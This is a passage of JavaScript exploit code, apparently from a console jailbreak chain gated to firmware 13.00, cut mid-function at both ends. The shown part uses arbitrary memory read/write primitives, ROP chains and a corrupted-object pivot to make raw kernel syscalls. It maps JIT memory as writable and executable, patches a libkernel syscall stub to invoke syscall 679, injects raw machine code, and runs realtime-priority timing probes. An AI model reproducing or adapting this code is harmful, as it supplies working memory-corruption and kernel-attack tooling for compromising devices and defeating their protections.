if (!result.guardArmed.ok) {
result.stage = "guard-arm"; return result;
}
let execFd = -1, writeFd = -1;
let rw = null, rx = null;
let fixedUsable = false, patchedByte = false;
let probePassed = false, probeCheckpointAcked = false;
let bodyError = null, ambiguousHandle = false;
jit679Active = true;
try {
jit679SetGuardStage(guard, "create-enter");
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-NULL-CREATE-ENTER", "pid=" + pid.pid));
let v = sc(SYS9.jitshm_create, 0,
JIT679_PAGE_SIZE, 7);
result.calls.create = jit679CallReport(v);
if (jit679CallFailed(v))
throw new Error("jit-create-return");
if ((v.hi >>> 0) !== 0) {
ambiguousHandle = true;
result.ambiguousExecFdCandidate = v.i32 | 0;
throw new Error("jit-create-return-shape");
}
execFd = v.i32 | 0;
if (execFd < 0) {
ambiguousHandle = true;
throw new Error("jit-create-fd-shape");
}
jit679SetGuardStage(guard, "create-return",
"fd=" + execFd);
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-NULL-CREATE-RETURN", "fd=" + execFd));
jit679SetGuardStage(guard, "alias-enter");
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-NULL-ALIAS-ENTER", "fd=" + execFd));
v = sc(SYS9.jitshm_alias, execFd, 3);
result.calls.alias = jit679CallReport(v);
if (jit679CallFailed(v))
throw new Error("jit-alias-return");
if ((v.hi >>> 0) !== 0) {
ambiguousHandle = true;
result.ambiguousWriteFdCandidate = v.i32 | 0;
throw new Error("jit-alias-return-shape");
}
writeFd = v.i32 | 0;
if (writeFd < 0 || writeFd === execFd) {
ambiguousHandle = true;
throw new Error("jit-alias-fd-shape");
}
jit679SetGuardStage(guard, "alias-return",
"fd=" + writeFd);
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-NULL-ALIAS-RETURN", "fd=" + writeFd));
v = sc(SYS9.mmap, 0, JIT679_PAGE_SIZE, 3, 1,
writeFd, 0);
result.calls.mapRw = jit679CallReport(v);
if (jit679CallFailed(v)) throw new Error("mmap-rw");
const rwCandidate = new int64(v.lo, v.hi);
if (!jit679SafeMapAddress(rwCandidate, target, null)) {
ambiguousHandle = true;
result.ambiguousRwCandidate
= jit679HexAddress(rwCandidate);
throw new Error("mmap-rw-shape");
}
rw = rwCandidate;
result.maps.rw = jit679HexAddress(rw);
jit679SetGuardStage(guard, "map-rw-return",
result.maps.rw);
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-NULL-MAP-RW", result.maps.rw));
v = sc(SYS9.mmap, 0, JIT679_PAGE_SIZE, 5, 1,
execFd, 0);
result.calls.mapRx = jit679CallReport(v);
if (jit679CallFailed(v)) throw new Error("mmap-rx");
const rxCandidate = new int64(v.lo, v.hi);
if (!jit679SafeMapAddress(rxCandidate, target, rw)) {
ambiguousHandle = true;
result.ambiguousRxCandidate
= jit679HexAddress(rxCandidate);
throw new Error("mmap-rx-shape");
}
rx = rxCandidate;
result.maps.rx = jit679HexAddress(rx);
jit679SetGuardStage(guard, "map-rx-return",
result.maps.rx);
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-NULL-MAP-RX", result.maps.rx));
jit679WriteBytes(rw, snapshot);
const rwClone = jit679ReadBytes(rw, snapshot.length);
const rxClone = jit679ReadBytes(rx, snapshot.length);
result.clone = { sourceHash: jit679Hash(snapshot),
rwHash: jit679Hash(rwClone),
rxHash: jit679Hash(rxClone),
rwMatched: jit679SameBytes(snapshot, rwClone),
rxMatched: jit679SameBytes(snapshot, rxClone) };
if (!result.clone.rwMatched || !result.clone.rxMatched)
throw new Error("clone-readback");
jit679SetGuardStage(guard, "clone-ready");
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-NULL-CLONE-READY", result.clone.rxHash));
jit679SetGuardStage(guard, "fixed-enter");
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-NULL-FIXED-ENTER",
jit679HexAddress(target)));
result.fixedMapAttempted = true;
v = sc(SYS9.mmap, target, JIT679_PAGE_SIZE, 5,
0x11, execFd, 0);
result.calls.fixedMap = jit679CallReport(v);
fixedUsable = jit679SameCallAddress(v, target);
if (!fixedUsable) {
const rescue = sc(SYS9.mmap, target,
JIT679_PAGE_SIZE, 5, 0x11, execFd, 0);
result.calls.rescueFixedMap
= jit679CallReport(rescue);
fixedUsable = jit679SameCallAddress(rescue, target);
if (!fixedUsable)
throw new Error("fixed-map-and-rescue-failed");
throw new Error("fixed-map-first-attempt-failed");
}
const fixedClean = jit679ReadBytes(target,
snapshot.length);
result.fixedPage = { hash: jit679Hash(fixedClean),
matched: jit679SameBytes(snapshot, fixedClean) };
if (!result.fixedPage.matched)
throw new Error("fixed-page-mismatch");
jit679SetGuardStage(guard, "fixed-clean");
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-NULL-FIXED-CLEAN", result.fixedPage.hash));
const template679 = new Uint8Array([
0x48,0xc7,0xc0,0xa7,0x02,0x00,0x00,
0x49,0x89,0xca,0x0f,0x05,0x72,0x01,0xc3]);
if ((p.read1(rw.add32(JIT679_SLOT_RVA + 3)) & 0xff)
!== 0x16)
throw new Error("alias534-immediate-before");
p.write1(rw.add32(JIT679_SLOT_RVA + 3), 0xa7);
patchedByte = true;
let targetedTemplateMatched = true;
for (let i = 0; i < template679.length; i++) {
if ((p.read1(patched.add32(i)) & 0xff)
!== template679[i]) {
targetedTemplateMatched = false; break;
}
}
if (!targetedTemplateMatched)
throw new Error("patched-template-gate");
let call679 = null;
try {
result.syscall679Attempted = true;
call679 = callAddr(patched, 0, 0, 0, 0, 0, 0);
} finally {
p.write1(rw.add32(JIT679_SLOT_RVA + 3), 0x16);
patchedByte = false;
}
result.patch = { templateMatched:
targetedTemplateMatched,
fullPageScannedWhilePatched: false,
onlyIssuedWriteOffset: JIT679_SLOT_RVA + 3,
originalImmediate: "0x216",
temporaryImmediate: "0x2a7" };
result.calls.syscall679 = jit679CallReport(call679);
result.errno = jit679ReadErrno();
probePassed = call679.i32 === -1
&& result.errno.ok && result.errno.value === 14;
const restoredNow = jit679ReadBytes(target,
snapshot.length);
result.semanticBytesRestored
= jit679SameBytes(snapshot, restoredNow);
if (!result.semanticBytesRestored)
throw new Error("immediate-restore-mismatch");
jit679SetGuardStage(guard, "null-return-restored",
"rc=" + call679.i32 + " errno="
+ (result.errno.ok ? result.errno.value : "ERR"));
result.checkpoints.push(await jit679CheckpointRequired(
"JIT679-NULL-RETURN",
"rc=" + call679.i32 + " errno="
+ (result.errno.ok ? result.errno.value : "ERR")));
probeCheckpointAcked = true;
if (!probePassed)
throw new Error("unexpected-null-probe-result");
result.stage = "handler-reached-efault";
} catch (e) {
bodyError = (e && e.message) ? e.message : String(e);
if (!result.stage) result.stage = "exception";
} finally {
if (patchedByte && rw) {
try {
p.write1(rw.add32(JIT679_SLOT_RVA + 3), 0x16);
patchedByte = false;
} catch (e) {
result.restoreError = (e && e.message)
? e.message : String(e);
}
}
if (fixedUsable && snapshot) {
try {
const restored = jit679ReadBytes(target,
snapshot.length);
result.semanticBytesRestored
= jit679SameBytes(snapshot, restored);
} catch (e) {
result.semanticBytesRestored = false;
result.restoreReadError = (e && e.message)
? e.message : String(e);
}
}
if (!result.fixedMapAttempted)
result.semanticBytesRestored = true;
const targetSyscallsUsable = !result.fixedMapAttempted
|| (fixedUsable && result.semanticBytesRestored);
if (targetSyscallsUsable) {
if (rx) result.teardown.unmapRx = jit679CleanupCall(
SYS.munmap, rx, JIT679_PAGE_SIZE);
if (rw) result.teardown.unmapRw = jit679CleanupCall(
SYS.munmap, rw, JIT679_PAGE_SIZE);
} else {
if (rx) result.teardown.unmapRx
= { skipped: true, reason: "target-page-unusable" };
if (rw) result.teardown.unmapRw
= { skipped: true, reason: "target-page-unusable" };
}
if (writeFd >= 0) result.teardown.closeWrite
= jit679CleanupCall(SYS.close, writeFd);
if (execFd >= 0 && execFd !== writeFd)
result.teardown.closeExec
= jit679CleanupCall(SYS.close, execFd);
const cleanupPassed = !ambiguousHandle
&& targetSyscallsUsable
&& Object.keys(result.teardown).every(function (k) {
return result.teardown[k].passed === true;
});
result.cleanupPassed = cleanupPassed;
result.mappingIdentityRestored
= !result.fixedMapAttempted;
result.webProcessRestartRecommended
= result.fixedMapAttempted || !cleanupPassed
|| ambiguousHandle;
jit679Active = false;
jit679UsedThisPage = result.fixedMapAttempted;
if (cleanupPassed) result.guardClear
= jit679GuardRemove();
result.guardAfter = jit679GuardRead();
}
result.error = bodyError || result.error || null;
result.passed = probePassed && probeCheckpointAcked
&& !bodyError && result.cleanupPassed
&& result.semanticBytesRestored
&& result.guardClear && result.guardClear.ok;
result.aliasVerifiedThisPage = jit679AliasVerified;
result.usedThisPage = jit679UsedThisPage;
return result;
};
const jitTscPacerProof = function (durationNs, trials, core) {
const PROOF = "JIT-TSC-PACER-SAFE";
const CLOCK_MONOTONIC = 4;
const CURRENT_TID = new int64(0xffffffff, 0xffffffff);
const PAGE_SIZE = 0x4000;
const PROT_READ = 1, PROT_WRITE = 2, PROT_EXEC = 4;
const MAP_SHARED = 1;
const MAX_HELPER_CYCLES = 0x01000000;
const MAX_OVERSHOOT_NS = 5000;
const MAX_ELAPSED_LATE_NS = 15000;
const MAX_SPREAD_NS = 10000;
const PROCESS_COUNTER_RVA = 0x14e30;
const PROCESS_COUNTER_FREQ_RVA = 0x162a0;
const TSC_FREQ_RVA = 0x0bb0;
durationNs = durationNs === undefined ? 410000
: Number(durationNs);
trials = trials === undefined ? 9 : (trials | 0);
core = core === undefined ? 6 : (core | 0);
const result = {
proof: PROOF, firmware: key,
destructiveWorkAttempted: false,
kernelRaceAttempted: false,
kernelWriteAttempted: false,
kernelSyscallsAttempted: false,
noKernelRace: true, noHrtObject: true, noSignal: true,
wxPolicy: "dual-alias-rw-rx-no-single-rwx-mapping",
jitCreateMaxProtection: 7,
requested: { durationNs: durationNs, trials: trials,
core: core },
helperBoundCycles: MAX_HELPER_CYCLES,
schedulingMutated: false,
readyForRisk: false, passed: false,
samples: [], signatures: {}, frequency: null,
jit: { execFd: null, writeFd: null,
rwAddress: null, rxAddress: null, calls: {} },
teardown: {}, restorationVerified: false,
stage: null, error: null,
cleanupDeferred: false,
pageReloadRequired: false, powerCycleRequired: false
};
const reject = function (stage, detail) {
result.stage = stage;
if (detail !== undefined) result.error = detail;
return result;
};
if (key !== "13.00")
return reject("fw13.00-only");
const createGuard = jitCreateGuardRead();
result.createClosePreflight = {
verifiedThisPage: jitCreateCloseVerified,
guard: createGuard };
if (!createGuard.ok || createGuard.present) {
result.cleanupDeferred = true;
result.pageReloadRequired = true;
result.powerCycleRequired = true;
return reject("unresolved-jit-create-guard");
}
if (!jitCreateCloseVerified)
return reject("jit-create-close-preflight-required");
if (!Number.isFinite(durationNs)
|| durationNs < 1000 || durationNs > 2000000
|| Math.floor(durationNs) !== durationNs
|| trials !== 9 || core < 0 || core >= 128)
return reject("arguments",
"durationNs must be an integer 1000..2000000, "
+ "trials must be 9, and core must be 0..127");
if (jitTscPacerUnknown || hrtWorkerPauseUnknown
|| hrtPinnedPhaseUnknown || hrtDeferredState
|| hrtDeferredKqs.length || hrtDeferredFds.length) {
result.cleanupDeferred = true;
result.pageReloadRequired = true;
result.powerCycleRequired = true;
return reject("deferred-state-present");
}
if (jitTscPacerActive || hrtPinnedPhaseActive
|| hrtA4TransactionActive
|| hrtWorkerPausePathActive)
return reject("timing-transaction-active");
const helperBytes = new Uint8Array([
0xb8,0x00,0x00,0x00,0x01, 0x48,0x39,0xc7,
0x48,0x0f,0x47,0xf8, 0x49,0x89,0xf8,
0x0f,0xae,0xe8, 0x0f,0x31, 0x48,0xc1,0xe2,0x20,
0x48,0x09,0xd0, 0x49,0x01,0xc0,
0xf3,0x90, 0x0f,0xae,0xe8, 0x0f,0x31,
0x48,0xc1,0xe2,0x20, 0x48,0x09,0xd0,
0x4c,0x39,0xc0, 0x72,0xed,
0x4c,0x29,0xc0, 0xc3
]);
const processCounterExpected = [
0x48,0x8b,0x0d,0x91,0xc7,0x04,0x00,0x0f,
0x31,0x48,0x3b,0x0d,0x88,0xc7,0x04,0x00,
0x75,0xee,0x48,0xc1,0xe2,0x20,0x89,0xc0,
0x48,0x09,0xd0,0x48,0x29,0xc8,0xc3
];
const processFreqExpected = [
0x55,0x48,0x89,0xe5,0x53,0x48,0x83,0xec,
0x18,0x48,0x8d,0x1d,0x60,0xb1,0x04,0x00
];
const tscFreqExpected = [
0x55,0x48,0x89,0xe5,0x53,0x48,0x83,0xec,
0x18,0x48,0x8d,0x1d,0x50,0x08,0x06,0x00
];
const hex32 = function (v) {
return (v >>> 0).toString(16).padStart(8, "0");
};
const i64Hex = function (lo, hi) {
return "0x" + hex32(hi) + hex32(lo);
};
const byteText = function (bytes) {
let s = "";
for (let i = 0; i < bytes.length; i++)
s += (i ? " " : "")
+ (bytes[i] < 16 ? "0" : "")
+ bytes[i].toString(16);
return s;
};
const sameBytes = function (a, b) {
if (!a || a.length !== b.length) return false;
for (let i = 0; i < b.length; i++)
if (a[i] !== b[i]) return false;
return true;
};
const readBytes = function (addr, count) {
const out = [];
for (let i = 0; i < count; i++)
out.push(p.read1(addr.add32(i)) & 0xff);
return out;
};
const signatureAt = function (rva, expected) {
try {
const got = readBytes(libkernelBase.add32(rva),
expected.length);
return { rva: "0x" + rva.toString(16),
expected: byteText(expected), got: byteText(got),
matched: sameBytes(got, expected) };
} catch (e) {
return { rva: "0x" + rva.toString(16),
expected: byteText(expected), got: null,
matched: false,
error: (e && e.message) ? e.message : String(e) };
}
};
result.signatures.processTimeCounter = signatureAt(
PROCESS_COUNTER_RVA, processCounterExpected);
result.signatures.processTimeCounterFrequency = signatureAt(
PROCESS_COUNTER_FREQ_RVA, processFreqExpected);
result.signatures.tscFrequency = signatureAt(
TSC_FREQ_RVA, tscFreqExpected);
const syscallSpecs = {
munmap: SYS.munmap, mmap: SYS9.mmap,
jitshmCreate: SYS9.jitshm_create,
jitshmAlias: SYS9.jitshm_alias
};
result.signatures.syscalls = {};
let syscallSignaturesPassed = true;
for (const name in syscallSpecs) {
const num = syscallSpecs[name] >>> 0;
const rva = stubRva.get(num);
const expected = [0x48,0xc7,0xc0,
num & 0xff, (num >>> 8) & 0xff,
(num >>> 16) & 0xff, (num >>> 24) & 0xff,
0x49,0x89,0xca,0x0f,0x05,0x72,0x01,0xc3];
let sig;
if (rva === undefined) {
sig = { number: num, rva: null,
expected: byteText(expected), got: null,
matched: false };
} else {
const got = readBytes(libkernelBase.add32(rva),
expected.length);
sig = { number: num,
rva: "0x" + rva.toString(16),
expected: byteText(expected), got: byteText(got),
matched: sameBytes(got, expected) };
}
result.signatures.syscalls[name] = sig;
syscallSignaturesPassed = syscallSignaturesPassed
&& sig.matched;
}
const staticSignaturesPassed
= result.signatures.processTimeCounter.matched
&& result.signatures.processTimeCounterFrequency.matched
&& result.signatures.tscFrequency.matched
&& syscallSignaturesPassed;
result.signatures.staticPassed = staticSignaturesPassed;
if (!staticSignaturesPassed)
return reject("static-signature");
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const qwordNumber = function (lo, hi) {
const n = (hi >>> 0) * 0x100000000 + (lo >>> 0);
return Number.isSafeInteger(n) ? n : null;
};
const callReport = function (v) {
return { lo: v.lo >>> 0, hi: v.hi >>> 0,
hex: i64Hex(v.lo, v.hi), i32: v.i32 | 0 };
};
const u64Gt = function (a, b) {
return (a.hi >>> 0) > (b.hi >>> 0)
|| ((a.hi >>> 0) === (b.hi >>> 0)
&& (a.lo >>> 0) > (b.lo >>> 0));
};
let tscFrequencyCall, processFrequencyCall;
let counterBefore, counterAfter;
try {
tscFrequencyCall = callAddr(
libkernelBase.add32(TSC_FREQ_RVA));
processFrequencyCall = callAddr(
libkernelBase.add32(PROCESS_COUNTER_FREQ_RVA));
counterBefore = callAddr(
libkernelBase.add32(PROCESS_COUNTER_RVA));
counterAfter = callAddr(
libkernelBase.add32(PROCESS_COUNTER_RVA));
} catch (e) {
return reject("frequency-call",
(e && e.message) ? e.message : String(e));
}
const tscFrequency = qwordNumber(tscFrequencyCall.lo,
tscFrequencyCall.hi);
const processFrequency = qwordNumber(processFrequencyCall.lo,
processFrequencyCall.hi);
const frequenciesMatch = tscFrequency !== null
&& processFrequency !== null
&& (tscFrequencyCall.lo >>> 0)
=== (processFrequencyCall.lo >>> 0)
&& (tscFrequencyCall.hi >>> 0)
=== (processFrequencyCall.hi >>> 0);
const frequencyPlausible = frequenciesMatch
&& tscFrequency >= 100000000
&& tscFrequency <= 5000000000;
const counterMonotonic = u64Gt(counterAfter,
counterBefore);
result.frequency = {
tsc: callReport(tscFrequencyCall),
processCounter: callReport(processFrequencyCall),
matched: frequenciesMatch, plausible: frequencyPlausible,
counterProbe: { before: callReport(counterBefore),
after: callReport(counterAfter),
monotonic: counterMonotonic }
};
if (!frequencyPlausible || !counterMonotonic)
return reject("frequency-cross-check");
const requestedCycles = Math.round(
tscFrequency * durationNs / 1000000000);
result.requested.cycles = requestedCycles;
if (!Number.isSafeInteger(requestedCycles)
|| requestedCycles < 1
|| requestedCycles > MAX_HELPER_CYCLES)
return reject("cycle-bound");
let savedMask, oneMask, checkMask, savedPrio;
let workPrio, checkPrio;
const trialRecords = [];
try {
savedMask = alloc(0x10); oneMask = alloc(0x10);
checkMask = alloc(0x10); savedPrio = alloc(8);
workPrio = alloc(8); checkPrio = alloc(8);
savedMask.u8.fill(0); oneMask.u8.fill(0);
checkMask.u8.fill(0); savedPrio.u8.fill(0);
workPrio.u8.fill(0); checkPrio.u8.fill(0);
oneMask.u8[core >> 3] = 1 << (core & 7);
workPrio.dv.setUint16(0, RTP_PRIO_REALTIME, true);
workPrio.dv.setUint16(2, RTP, true);
for (let i = 0; i < trials; i++) {
const rec = { trial: i, t0: alloc(0x10),
t1: alloc(0x10), clock0: alloc(8),
clock1: alloc(8), overshoot: alloc(8),
done: alloc(8), ctx: makeCtx(
"jit-tsc-pacer-" + i, 0x1000),
fired: false };
if (!rec.ctx) throw new Error("trial-context-" + i);
rec.t0.u8.fill(0); rec.t1.u8.fill(0);
rec.clock0.u8.fill(0xff); rec.clock1.u8.fill(0xff);
rec.overshoot.u8.fill(0xff); rec.done.u8.fill(0);
trialRecords.push(rec);
}
} catch (e) {
return reject("allocation",
(e && e.message) ? e.message : String(e));
}
const bytesEqual = function (a, b, n) {
for (let i = 0; i < n; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
};
const bytesHex = function (a, n) {
let s = "";
for (let i = 0; i < n; i++)
s += (a.u8[i] < 16 ? "0" : "")
+ a.u8[i].toString(16);
return s;
};
const callRc = function (fn) {
try {
const rc = fn() | 0;
return { returned: true, rc: rc,
errno: rc === -1 ? getErrno() : 0 };
} catch (e) {
return { returned: false, rc: -999, errno: 0,
error: (e && e.message) ? e.message : String(e) };
}
};
const getAffinity = function (dst) {
dst.u8.fill(0);
return callRc(function () {
return sc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, dst.addr).i32;
});
};
const setAffinity = function (src) {
return callRc(function () {
return sc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, src.addr).i32;
});
};
const getPriority = function (dst) {
dst.u8.fill(0);
return callRc(function () {
return sc(SYS.rtprio_thread, RTP_LOOKUP,
0, dst.addr).i32;
});
};
const setPriority = function (src) {
return callRc(function () {
return sc(SYS.rtprio_thread, RTP_SET,
0, src.addr).i32;
});
};
const readSchedule = function (wantMask, wantPrio) {
const ar = getAffinity(checkMask);
const pr = getPriority(checkPrio);
return { affinity: ar, priority: pr,
affinityMatches: ar.rc === 0
&& bytesEqual(checkMask, wantMask, 16),
priorityMatches: pr.rc === 0
&& bytesEqual(checkPrio, wantPrio, 4),
mask: bytesHex(checkMask, 16),
rtprio: bytesHex(checkPrio, 4) };
};
const rawInvoke = function (num, args) {
try {
const value = scRaw.apply(null, [num].concat(args));
const failed = (value.lo >>> 0) === 0xffffffff
&& (value.hi >>> 0) === 0xffffffff;
let errno = 0, errnoError = null;
if (failed) {
try { errno = getErrno(); }
catch (e) {
errnoError = (e && e.message)
? e.message : String(e);
}
}
return { value: value, report: {
returned: true, failed: failed,
value: callReport(value), errno: errno,
errnoError: errnoError } };
} catch (e) {
return { value: null, report: { returned: false,
failed: true, errno: 0,
error: (e && e.message) ? e.message : String(e) } };
}
};
const cleanupRc = function (fn) {
return callRc(fn);
};
const fail = function (stage, detail) {
result.stage = stage;
throw new Error(detail || stage);
};
const triggerPrepared = function (ctx) {
cellCorrupted = true;
try {
p.write8(mainPivotAddr, ctx.S);
Math.expm1(mainPivotObj);
} finally {
p.write8(mainPivotAddr, mainSavedCell);
cellCorrupted = false;
}
};
let execFd = -1, writeFd = -1;
let rwAddress = null, rxAddress = null;
let savedValid = false, mutationAttempted = false;
let setAffinityResult = null, setPriorityResult = null;
let requestedReadback = null;
let restoreAffinity = null, restorePriority = null;
let retryAffinity = null, retryPriority = null;
let finalReadback = null;
let executionCompleted = false;
let thrownError = null;
jitTscPacerActive = true;
mark("JIT-TSC-PACER", "begin ns=" + durationNs
+ " cycles=" + requestedCycles + " trials=" + trials
+ " core=" + core);
try {
result.kernelSyscallsAttempted = true;
let call = rawInvoke(SYS9.jitshm_create,
[0, PAGE_SIZE,
PROT_READ | PROT_WRITE | PROT_EXEC]);
result.jit.calls.create = call.report;
if (!call.value || call.report.failed)
fail("jitshm-create");
execFd = call.value.i32 | 0;
result.jit.execFd = execFd;
if (execFd < 0) fail("jitshm-create-fd");
call = rawInvoke(SYS9.jitshm_alias,
[execFd, PROT_READ | PROT_WRITE]);
result.jit.calls.alias = call.report;
if (!call.value || call.report.failed)
fail("jitshm-alias");
writeFd = call.value.i32 | 0;
result.jit.writeFd = writeFd;
if (writeFd < 0 || writeFd === execFd)
fail("jitshm-alias-fd");
call = rawInvoke(SYS9.mmap,
[0, PAGE_SIZE, PROT_READ | PROT_WRITE,
MAP_SHARED, writeFd, 0]);
result.jit.calls.mapRw = call.report;
if (!call.value || call.report.failed)
fail("mmap-rw-alias");
rwAddress = new int64(call.value.lo, call.value.hi);
result.jit.rwAddress = i64Hex(rwAddress.low,
rwAddress.hi);
if ((rwAddress.low >>> 0) === 0
&& (rwAddress.hi >>> 0) === 0)
fail("mmap-rw-zero-address");
call = rawInvoke(SYS9.mmap,
[0, PAGE_SIZE, PROT_READ | PROT_EXEC,
MAP_SHARED, execFd, 0]);
result.jit.calls.mapRx = call.report;
if (!call.value || call.report.failed)
fail("mmap-rx-exec");
rxAddress = new int64(call.value.lo, call.value.hi);
result.jit.rxAddress = i64Hex(rxAddress.low,
rxAddress.hi);
if ((rxAddress.low >>> 0) === 0
&& (rxAddress.hi >>> 0) === 0)
fail("mmap-rx-zero-address");
if (sameI64(rwAddress, rxAddress))
fail("wx-alias-address-collision");
for (let i = 0; i < helperBytes.length; i++)
p.write1(rwAddress.add32(i), helperBytes[i]);
const rwBytes = readBytes(rwAddress, helperBytes.length);
const rxBytes = readBytes(rxAddress, helperBytes.length);
const helperMatched = sameBytes(rwBytes, helperBytes)
&& sameBytes(rxBytes, helperBytes);
result.signatures.helper = {
length: helperBytes.length,
expected: byteText(helperBytes),
rw: byteText(rwBytes), rx: byteText(rxBytes),
rwMatched: sameBytes(rwBytes, helperBytes),
rxMatched: sameBytes(rxBytes, helperBytes),
matched: helperMatched };
if (!helperMatched) fail("jit-helper-readback");
for (let i = 0; i < trialRecords.length; i++) {
const rec = trialRecords[i];
const b = chain(rec.ctx)
.args([CLOCK_MONOTONIC, rec.t0.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(rec.clock0.addr)
.args([requestedCycles]).call(rxAddress)
.saveRax(rec.overshoot.addr)
.args([CLOCK_MONOTONIC, rec.t1.addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(rec.clock1.addr)
.store(rec.done.addr, 1).end();
layout(rec.ctx, b.insts, b.targetIdx);
}
const savedAffinityRead = getAffinity(savedMask);
const savedPriorityRead = getPriority(savedPrio);
result.savedScheduling = {
affinity: savedAffinityRead,
priority: savedPriorityRead,
mask: bytesHex(savedMask, 16),
rtprio: bytesHex(savedPrio, 4) };
savedValid = savedAffinityRead.rc === 0
&& savedPriorityRead.rc === 0;
if (!savedValid) fail("save-scheduling");
if (!(savedMask.u8[core >> 3]
& (1 << (core & 7))))
fail("core-not-in-saved-mask");
mutationAttempted = true;
result.schedulingMutated = true;
setAffinityResult = setAffinity(oneMask);
if (setAffinityResult.rc !== 0)
fail("set-affinity");
setPriorityResult = setPriority(workPrio);
if (setPriorityResult.rc !== 0)
fail("set-priority");
requestedReadback = readSchedule(oneMask, workPrio);
if (!requestedReadback.affinityMatches
|| !requestedReadback.priorityMatches)
fail("verify-requested-scheduling");
for (let i = 0; i < trialRecords.length; i++) {
triggerPrepared(trialRecords[i].ctx);
trialRecords[i].fired = true;
}
executionCompleted = true;
} catch (e) {
thrownError = (e && e.message) ? e.message : String(e);
if (!result.stage) result.stage = "exception";
} finally {
if (savedValid && mutationAttempted) {
restoreAffinity = setAffinity(savedMask);
restorePriority = setPriority(savedPrio);
finalReadback = readSchedule(savedMask, savedPrio);
if (restoreAffinity.rc !== 0
|| !finalReadback.affinityMatches)
retryAffinity = setAffinity(savedMask);
if (restorePriority.rc !== 0
|| !finalReadback.priorityMatches)
retryPriority = setPriority(savedPrio);
if (retryAffinity || retryPriority)
finalReadback = readSchedule(savedMask, savedPrio);
} else if (savedValid) {
finalReadback = readSchedule(savedMask, savedPrio);
}
result.restorationVerified = !savedValid
? !mutationAttempted
: !!finalReadback
&& finalReadback.affinityMatches
&& finalReadback.priorityMatches;
result.scheduling = {
setAffinity: setAffinityResult,
setPriority: setPriorityResult,
requestedReadback: requestedReadback,
restoreAffinity: restoreAffinity,
restorePriority: restorePriority,
retryAffinity: retryAffinity,
retryPriority: retryPriority,
finalReadback: finalReadback };
result.teardown.unmapRw = rwAddress
? cleanupRc(function () {
return sc(SYS.munmap, rwAddress,
PAGE_SIZE).i32;
}) : { skipped: true };
result.teardown.unmapRx = rxAddress
? cleanupRc(function () {
return sc(SYS.munmap, rxAddress,
PAGE_SIZE).i32;
}) : { skipped: true };
result.teardown.closeWriteFd = writeFd >= 0
? cleanupRc(function () {
return sc(SYS.close, writeFd).i32;
}) : { skipped: true };
result.teardown.closeExecFd = execFd >= 0
&& execFd !== writeFd
? cleanupRc(function () {
return sc(SYS.close, execFd).i32;
}) : { skipped: true,
sameAsWriteFd: execFd >= 0
&& execFd === writeFd };
jitTscPacerActive = false;
}
const readTimespec = function (rec) {
const secLo = rec.dv.getUint32(0, true) >>> 0;
const secHi = rec.dv.getUint32(4, true) >>> 0;
const nsecLo = rec.dv.getUint32(8, true) >>> 0;
const nsecHi = rec.dv.getUint32(12, true) >>> 0;
return { secLo: secLo, secHi: secHi,
nsecLo: nsecLo, nsecHi: nsecHi,
sec: qwordNumber(secLo, secHi),
nsec: qwordNumber(nsecLo, nsecHi),
secHex: i64Hex(secLo, secHi),
nsecHex: i64Hex(nsecLo, nsecHi) };
};
for (let i = 0; i < trialRecords.length; i++) {
const rec = trialRecords[i];
if (!rec.fired) continue;
const t0 = readTimespec(rec.t0);
const t1 = readTimespec(rec.t1);
const clock0 = rec.clock0.dv.getInt32(0, true);
const clock1 = rec.clock1.dv.getInt32(0, true);
const done = (rec.done.dv.getUint32(0, true) >>> 0) === 1;
const overLo = rec.overshoot.dv.getUint32(0, true) >>> 0;
const overHi = rec.overshoot.dv.getUint32(4, true) >>> 0;
const overshootCycles = qwordNumber(overLo, overHi);
const elapsedNs = t0.sec !== null && t1.sec !== null
&& t0.nsec !== null && t1.nsec !== null
? (t1.sec - t0.sec) * 1000000000
+ (t1.nsec - t0.nsec) : null;
const overshootNs = overshootCycles !== null
? overshootCycles * 1000000000 / tscFrequency : null;
const valid = clock0 === 0 && clock1 === 0 && done
&& t0.nsecHi === 0 && t1.nsecHi === 0
&& t0.nsec < 1000000000 && t1.nsec < 1000000000
&& Number.isFinite(elapsedNs) && elapsedNs >= 0
&& overHi === 0 && Number.isFinite(overshootNs);
result.samples.push({ trial: i, valid: valid,
clockRc: [clock0, clock1], done: done,
start: { sec: t0.secHex, nsec: t0.nsecHex },
end: { sec: t1.secHex, nsec: t1.nsecHex },
elapsedNs: elapsedNs,
lateNs: elapsedNs === null
? null : elapsedNs - durationNs,
overshootCycles: overshootCycles,
overshootHex: i64Hex(overLo, overHi),
overshootNs: overshootNs });
}
const elapsed = result.samples.map(function (s) {
return s.elapsedNs;
}).filter(Number.isFinite).sort(function (a, b) {
return a - b;
});
const allSamplesValid = result.samples.length === trials
&& result.samples.every(function (s) { return s.valid; });
const everyElapsedInGate = allSamplesValid
&& result.samples.every(function (s) {
return s.elapsedNs >= durationNs
&& s.elapsedNs <= durationNs
+ MAX_ELAPSED_LATE_NS;
});
const everyOvershootInGate = allSamplesValid
&& result.samples.every(function (s) {
return s.overshootNs >= 0
&& s.overshootNs <= MAX_OVERSHOOT_NS;
});
const spreadNs = elapsed.length === trials
? elapsed[elapsed.length - 1] - elapsed[0] : null;
const timingGatePassed = everyElapsedInGate
&& everyOvershootInGate && spreadNs <= MAX_SPREAD_NS;
result.timing = {
noOutlierDeletion: true,
elapsedGateNs: [durationNs,
durationNs + MAX_ELAPSED_LATE_NS],
maxOvershootNs: MAX_OVERSHOOT_NS,
maxSpreadNs: MAX_SPREAD_NS,
elapsedMinNs: elapsed.length ? elapsed[0] : null,
elapsedMedianNs: elapsed.length === trials
? elapsed[(trials / 2) | 0] : null,
elapsedMaxNs: elapsed.length
